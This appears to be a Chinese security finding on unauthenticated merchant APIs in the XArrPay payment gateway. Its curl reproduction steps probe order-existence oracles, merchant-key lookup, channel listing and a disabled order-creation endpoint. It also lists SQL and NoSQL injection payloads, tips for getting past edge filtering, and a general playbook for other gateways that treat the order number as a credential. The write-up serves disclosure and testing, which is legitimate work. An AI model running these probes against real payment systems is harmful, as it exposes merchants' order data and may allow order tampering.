# XArrPay 商户端零鉴权面族：5 个订单 oracle + 商户 key 查询 + 通道枚举

## 一句话
XArrPay 易支付网关的**商户端**（不是 /mapi.php 那个对外支付入口）有一整族 `/api/order/*` 接口，把 **order_id 当成唯一凭据**：拿到单号即可零账号读取订单全量详情、支付状态、base64 支付码、语音播报配置，还能判定单号是否存在并可改写支付方式。同一路由族里 `/api/cashier/parse` 按 `key` 直查商户表、`/api/pay/types` 匿名枚举全站支付通道。

本条目实测增量：`/api/order/chose-type`、`/api/order/audio`、`/api/order/create-test`、`/api/cashier/parse`、`/api/pay/types` 五个面（`info / status / qrcode` 三个面在另一条 finding 已确认，合并后共 **5 个独立订单 oracle**：info / status / qrcode / audio / chose-type）。

## 前置条件
- 目标 443 可达；**零账号 / 零 Cookie / 零 Token / 零 Authorization**。
- `curl` 必须 `-sk --noproxy '*'` 直连：走代理会被边缘改写或 TLS 断连，造成全阴性假阴性。
- 桌面 Chrome UA（空 UA 易被边缘 403）。
- 一个订单号：从支付跳转页 `/pay/{order_id}`、分享链接、客服记录、或本族其他读取面获得；格式形如 `20261112033049253932`（日期+时分秒+序号，跨实例需重新取样判断是否可推算）。
- 路径清单来源：商户端 SPA 的 `/static/js/*` chunk，grep `"/api/` 可提全量（本实例 171 条）。

## 复现步骤

### 0) 路径测绘（先拿全量面，再逐条打，避免手工挑点遗漏）
```bash
T=https://<TARGET>
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
curl -sk --noproxy '*' -A "$UA" "$T/" -o idx.html
# 从 idx.html 枚举 /static/js/*.js，全部下载后提取：
grep -ohE '"/api/[a-zA-Z0-9_/\-]+"' *.js | sort -u > api-paths.txt
```

### 1) 订单存在性 oracle A —— `POST /api/order/chose-type`（同时是状态写入口）
```bash
# 不存在的单号
curl -sk --noproxy '*' -A "$UA" -X POST "$T/api/order/chose-type" \
  -H 'Content-Type: application/json' \
  -d '{"order_id":"20260101000000000000","pay_type":"alipay"}'
# → HTTP 200 / 65B  {"code":502,"message":"订单不存在","data":{},"redirect":""}

# 真实单号
curl -sk --noproxy '*' -A "$UA" -X POST "$T/api/order/chose-type" \
  -H 'Content-Type: application/json' \
  -d '{"order_id":"<REAL_ORDER_ID>","pay_type":"alipay"}'
# → HTTP 200 / 80B  {"code":502,"message":"订单已经选择支付方式","data":{},"redirect":""}
```
**判据**：HTTP 都是 200，靠 `message` + 体积区分（65B「订单不存在」vs 80B「订单已经选择支付方式」）。
对照（必须做，用来排除"所有输入都同一个响应"）：
| 入参 | 响应 |
|---|---|
| `{"order_id":null}` / `{"order_id":""}` | 51「订单号不能为空」 |
| `{"order_id":["..."]}` | 502「订单不存在」 |
| `{"order_id":"...' OR '1'='1"}` | 502「订单不存在」（未放大 ⇒ 非注入） |

⚠️ 该接口本身就是**改写支付方式的状态变更入口**：对"尚未选择支付方式"的新订单，匿名者可否改写 `pay_type` 需另做实测（本样本单已选过，未能验证）。只做存在性判定时请用已选的单号 + 明显无效的 pay_type，避免产生真实状态变更。

### 2) 订单存在性 oracle B + 订单配置读取 —— `POST /api/order/audio`
```bash
curl -sk --noproxy '*' -A "$UA" -X POST "$T/api/order/audio" \
  -H 'Content-Type: application/json' -d '{"order_id":"<REAL_ORDER_ID>"}'
# → HTTP 200 / 107B {"code":200,"message":"success","data":{"audio_enable":2,"audio_url":"","audio_content":""},"redirect":""}

curl -sk --noproxy '*' -A "$UA" -X POST "$T/api/order/audio" \
  -H 'Content-Type: application/json' -d '{"order_id":"20260101000000000000"}'
# → HTTP 200 / 77B  {"code":404,"message":"订单未找到或已过期","data":{},"redirect":""}
```
**判据**：同接口 `body.code` 200/404 + 107B/77B 双态。注意 HTTP 状态码都是 200，**必须看 body**。

### 3) 匿名建单面存在性（当前被开关关闭）—— `POST /api/order/create-test`
按顺序推进参数，证明"参数校验发生在开关判定之前"：
```bash
P="$T/api/order/create-test"; J='Content-Type: application/json'
curl -sk --noproxy '*' -A "$UA" -X POST "$P" -H "$J" -d '{}'                                              # 51 外部订单号不能为空       (63B)
curl -sk --noproxy '*' -A "$UA" -X POST "$P" -H "$J" -d '{"out_order_id":"TESTX2"}'                        # 51 请输入订单金额           (57B)
curl -sk --noproxy '*' -A "$UA" -X POST "$P" -H "$J" -d '{"out_order_id":"TESTX2","amount":"1"}'            # 51 请输入商品标题           (57B)
curl -sk --noproxy '*' -A "$UA" -X POST "$P" -H "$J" \
  -d '{"out_order_id":"TESTX2","amount":"1","subject":"t","pay_type":"alipay","client_ip":"127.0.0.1"}'      # 502 当前系统未开放支付测试功能 (89B)
```
**判据**：参数链能一路推进到业务判定，说明路由零鉴权、契约完整；止步点是站点开关 `pay_demo_enable=0`，不是鉴权。**一旦运营方开启支付测试，这就是匿名免鉴权建单 + 取支付链接的完整链路** → 这是个"开关即提权"的潜伏面，复查时应优先重测。

### 4) 商户 key 零鉴权查询入口 —— `POST /api/cashier/parse`
```bash
curl -sk --noproxy '*' -A "$UA" -X POST "$T/api/cashier/parse" -H 'Content-Type: application/json' -d '{}'
# → {"code":51,"message":"key is empty","data":null}                      (48B)  ← 字段确实被读取

curl -sk --noproxy '*' -A "$UA" -X POST "$T/api/cashier/parse" -H 'Content-Type: application/json' -d '{"key":"test"}'
# → {"code":502,"message":"商户信息异常","data":{},"redirect":""}          (68B)
```
**判据**：`{}` 与 `{"key":null}` 都回 `key is empty` ⇒ 该字段进入了业务逻辑；任意非空 key 回「商户信息异常」⇒ 按 key 查了商户表。
**该端点不需要登录**，是通往 `/api/user/secret`（商户 API 密钥）最直接的零鉴权查询点。

**注入阴性结论（别重复走）**：`test` / `1` / `["a"]` / `{{7*7}}` / `' OR '1'='1` / `' UNION SELECT 1-- -` / `{"$ne":null}` / `x' AND SLEEP(3)-- -` / `x'||SLEEP(3)#` 共 9 种变体，响应**逐字节相同**（502/68B），时延 0.29–0.39s 零梯度 ⇒ 参数化查询，SQL/NoSQL 注入不成立。

### 5) 匿名枚举支付通道 —— `POST /api/pay/types`
```bash
curl -sk --noproxy '*' -A "$UA" -X POST "$T/api/pay/types" -H 'Content-Type: application/json' -d '{}'
# → 200 / 273B {"code":200,"message":"success","data":[{"label":"支付宝","value":"alipay"},{"label":"微信","value":"wxpay"},{"label":"QQ","value":"qqpay"}],"redirect":""}
```

### 6) 全量面复核（必做，否则会漏面）
对第 0 步提取的路径清单做 **GET + POST(空 JSON) 两轮**扫描，间隔 0.4–0.55s/请求：
- 本实例除既有的 `/api/config`、`/api/confs`、`/api/login/captcha`、`/api/register/captcha`、`/api/login/channels` 外，新增零鉴权：`/api/pay/types`、`/api/order/audio`、`/api/order/chose-type`、`/api/order/create-test`、`/api/order/create-cashier`、`/api/cashier/parse`；
- 其余全部 `72B「请重新登录」` 或 `59B「Not Found」`，无 5xx、无差异化响应 —— 这两个响应本身就是负控基线，可用来判断"接口存在但需登录" vs "路由不存在"。

## 判据表
| 接口 | 输入 | 响应 | 含义 |
|---|---|---|---|
| `/api/order/chose-type` | 不存在 order_id | 200 / 65B `code:502 订单不存在` | 未命中 |
| `/api/order/chose-type` | 真实已选单 | 200 / 80B `code:502 订单已经选择支付方式` | **存在** |
| `/api/order/chose-type` | null / 空串 | 51 `订单号不能为空` | 参数未进业务层 |
| `/api/order/audio` | 真实单 | 200 / 107B `code:200` + audio_enable/audio_url/audio_content | **存在 + 配置泄露** |
| `/api/order/audio` | 不存在单 | 200 / 77B `code:404 订单未找到或已过期` | 未命中 |
| `/api/order/create-test` | 逐步补参 | 51→51→51→502 未开放 | 零鉴权、契约完整、开关关闭 |
| `/api/cashier/parse` | `{}` / `null` | 48B `key is empty` | 字段被读取 |
| `/api/cashier/parse` | 任意 key | 68B `商户信息异常` | **查了商户表** |
| `/api/pay/types` | `{}` | 200 / 273B 通道数组 | **匿名枚举成功** |
| 任意不存在路由 | — | 59B `Not Found` | 负控 |

## 证伪条件
- 这些接口在零 Cookie 时返回 401/403；或
- `chose-type` 对「不存在订单」与「已选支付方式订单」返回同一 message；或
- `audio` 对两种单号返回同一 body。
本次两组对照稳定复现，证伪未触发。

## 影响与边界
- 零凭据即可：① 用 `chose-type` / `audio` 对任意候选单号做存在性二值判定（与已知的 `info=485B 全量详情` / `status=133B 状态` / `qrcode=base64 支付码` 组成 **5 个独立 oracle**，可交叉验证、避免单接口误报）；② 匿名读到订单语音播报配置与全站支付通道清单；③ 对**尚未选择支付方式的新订单**尝试匿名改写 `pay_type`（未实测，属疑点）。
- 根因是同一套访问控制假设「**订单号本身就是凭据**」，属网关的体系性设计缺陷，不是单点疏漏。所有 `/api/order/*` 面都应一并按"order_id 即 bearer"评估。
- 读到的是订单**元数据/配置**，未直接拿到用户库、兑换凭证库或资金下发链路的写权 → 定 **medium**。

## 失败时的常见原因
1. **走代理**：响应被改写或 TLS 断连 → 全阴性。必须 `--noproxy '*'`（python 用 `trust_env=False`）。
2. **只看 HTTP 状态码**：本族全部返回 HTTP 200，判据在 `body.code` 与 `body.message` 的字面量/体积上。
3. **参数没补齐就下结论**：`create-test` 必须一路补到 `subject`，才能看到「未开放」而不是「不能为空」。
4. **拿 `/mapi.php` 的结论套这里**：`/mapi.php` 是商户→网关的对外支付接口，判据是 pid；这里商户端 `/api/*` 判据是 order_id，两套不能混。
5. **空 UA / 无 `Content-Type: application/json`**：边缘 403 或后端把 body 当表单，表现成"接口不存在"。
6. **单号来自别的时间片**：订单号含日期+时间+序号，过期单会回「订单未找到或已过期」，不要误判成"接口无此功能"。

## 通用化
任何"订单号即凭据"的网关/收银台，按这四步走：
1. **提全量面**：从前端 chunk 提 `/api/` 路径，不靠猜；
2. **两轮扫描**：GET + POST 空 JSON，用 `72B 请重新登录` / `59B Not Found` 做二值负控，圈出真正的零鉴权 handler；
3. **双态差分**：每个候选面各打一个真实单号 + 一个伪造单号，比对 message/体积/body.code（不要只看 HTTP 码）；
4. **找写面**：同族里带 `chose-type` / `create-*` / `cancel` / `switch-*` 字样的，单独评估是否可匿名改状态；参数链能推进到业务判定就说明鉴权缺失，即便当前被开关关闭也要记录（开关即提权）。